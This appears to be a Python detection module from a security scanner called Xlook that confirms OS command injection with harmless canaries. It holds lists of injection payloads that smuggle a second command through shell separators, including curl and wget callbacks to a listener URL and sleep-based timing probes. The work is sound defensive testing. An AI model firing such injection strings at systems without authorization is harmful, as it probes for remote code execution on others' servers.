"""Command injection detection (detection-only).

OS command injection (CWE-78) is the top route to remote code execution: a
request value reaches a shell, and characters like ; | & $() `` start a new
command. Xlook detects the SINK the same safe way it detects blind SQLi - with a
harmless canary, never a real command:

  * OOB canary (needs --oob): inject a payload that, IF it reached a shell, would
    fetch a unique Xlook URL (curl/wget). If our listener is hit, the injection
    is confirmed - without running anything but an HTTP request.
  * Timing canary (needs --sqli-time): inject a payload that, IF it reached a
    shell, would `sleep` N seconds. If the response pauses ~N seconds, a
    zero-second control stays fast, and it repeats, the sink is confirmed.

It never injects a destructive command - only a sleep or a callback fetch.
Confirming real code execution is the hunter's manual, authorized step.
"""
import random
import string

from ..findings import finding

# {u} is replaced with the Xlook OOB canary URL. Each separator breaks out of the
# original command; the fetcher (curl/wget) reaches our listener if a shell runs it.
OOB_PAYLOADS = [
    ";curl {u}", "|curl {u}", "&&curl {u}", "$(curl {u})", "`curl {u}`",
    ";wget -q -O- {u}", "\ncurl {u}",
]
# {n} is the sleep length in seconds.
TIME_PAYLOADS = [
    ";sleep {n}", "|sleep {n}", "&&sleep {n}", "$(sleep {n})", "`sleep {n}`", "\nsleep {n}",
]


def _token(n=10):
    return "xc" + "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


def detect(send, name, carrier, base_value="1", listener=None, sleep_seconds=0, log=None):
    """`send(value)` sends value in the injection point and returns a Response.
    Returns a finding dict or None. OOB first (strongest), then timing."""
    log = log or (lambda *a: None)

    # 1) out-of-band confirmation (needs a listener) --------------------------
    # Fire every canary first, then wait ONCE - otherwise a non-vulnerable point
    # would cost (payloads x timeout) seconds of waiting for hits that never come.
    if listener is not None:
        fired = []
        for tmpl in OOB_PAYLOADS:
            token = _token()
            try:
                send(base_value + tmpl.format(u=listener.url(token)))
                fired.append((tmpl, token))
            except Exception:  # noqa: BLE001
                continue
        import time as _t
        for attempt in (0, 1):
            for tmpl, token in fired:
                if listener.was_hit(token, wait=0):
                    return _finding(name, carrier, "out-of-band",
                                    f"the payload {tmpl.format(u='<canary>')!r} made the server call our canary URL",
                                    "server fetched the Xlook canary", send)
            if attempt == 0 and fired:
                _t.sleep(1.5)                          # nothing arrived synchronously; give an async fetch a moment

    # 2) timing confirmation (heavy; needs --sqli-time) -----------------------
    if sleep_seconds and sleep_seconds > 0:
        base = send(base_value)
        if base is None or base.status is None:
            return None
        base_t = min(base.elapsed or 1.0, (send(base_value).elapsed or 1.0))
        for tmpl in TIME_PAYLOADS:
            r = send(base_value + tmpl.format(n=sleep_seconds))
            if r is None or r.status is None:
                continue
            if r.elapsed >= base_t + sleep_seconds * 0.8:
                fast = send(base_value + tmpl.format(n=0))                 # zero-sleep must be fast
                slow2 = send(base_value + tmpl.format(n=sleep_seconds))    # and it must repeat
                if fast and slow2 and fast.elapsed < base_t + sleep_seconds * 0.5 <= slow2.elapsed:
                    return _finding(name, carrier, "time-based",
                                    f"the server paused ~{sleep_seconds}s when asked to ({tmpl.format(n=sleep_seconds).strip()})",
                                    f"delay {r.elapsed:.1f}s vs {base_t:.1f}s baseline", send)
    return None


def _finding(name, carrier, technique, reason, evidence, send):
    return finding("critical", "command_injection",
                  f"OS command injection in {carrier} '{name}' ({technique})",
                  f"The {carrier} '{name}' reaches an operating-system command without being safely separated from it: "
                  f"{reason}. An attacker could run commands on the server (full compromise). (Detection only - Xlook "
                  "used a harmless sleep/callback canary and ran no real command.)",
                  "Never pass user input to a shell. Use a library API, or pass arguments as a list with no shell and an "
                  "allow-list for each value.",
                  getattr(send, "where", name), evidence=f"{technique}: {evidence}", confidence="confirmed")
